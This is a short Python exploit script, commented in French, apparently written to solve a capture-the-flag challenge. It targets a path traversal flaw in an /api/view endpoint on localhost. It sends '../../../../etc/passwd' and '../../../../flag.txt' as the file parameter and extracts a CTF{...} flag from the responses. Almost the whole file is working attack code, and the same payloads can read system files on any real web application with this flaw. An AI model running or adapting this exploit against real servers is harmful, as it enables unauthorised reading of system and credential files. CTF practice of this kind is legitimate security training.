"""
Script d'exploitation automatisé pour le défi Path Traversal & Arbitrary File Read.
Récupère les fichiers /etc/passwd et /flag.txt via une traversée de répertoire sur /api/view.
"""
import re
import requests

TARGET_URL = "http://localhost:80"

def exploit(base_url: str = TARGET_URL):
    print(f"[*] Début de l'exploitation Path Traversal sur {base_url}...")

    # Tentative 1 : /etc/passwd
    payload_passwd = "../../../../etc/passwd"
    print(f"[*] Tentative de lecture de /etc/passwd avec : {payload_passwd}")

    try:
        r = requests.get(f"{base_url}/api/view", params={"file": payload_passwd}, timeout=5)
        data = r.json()
        content = data.get("content", "")

        m = re.search(r"CTF\{[^}]+\}", content)
        if m:
            flag = m.group(0)
            print(f"\n[🏆] Flag extrait depuis /etc/passwd avec succès : {flag}")
            return flag

        # Tentative 2 : /flag.txt
        payload_flag = "../../../../flag.txt"
        print(f"[*] Tentative de lecture de /flag.txt avec : {payload_flag}")
        r2 = requests.get(f"{base_url}/api/view", params={"file": payload_flag}, timeout=5)
        data2 = r2.json()
        content2 = data2.get("content", "")

        m2 = re.search(r"CTF\{[^}]+\}", content2)
        if m2:
            flag = m2.group(0)
            print(f"\n[🏆] Flag extrait depuis /flag.txt avec succès : {flag}")
            return flag

        print("[-] Flag introuvable dans les réponses.")
        return None
    except Exception as e:
        print(f"[!] Erreur requête : {e}")
        return None

if __name__ == "__main__":
    import sys
    url = sys.argv[1] if len(sys.argv) > 1 else TARGET_URL
    exploit(url)
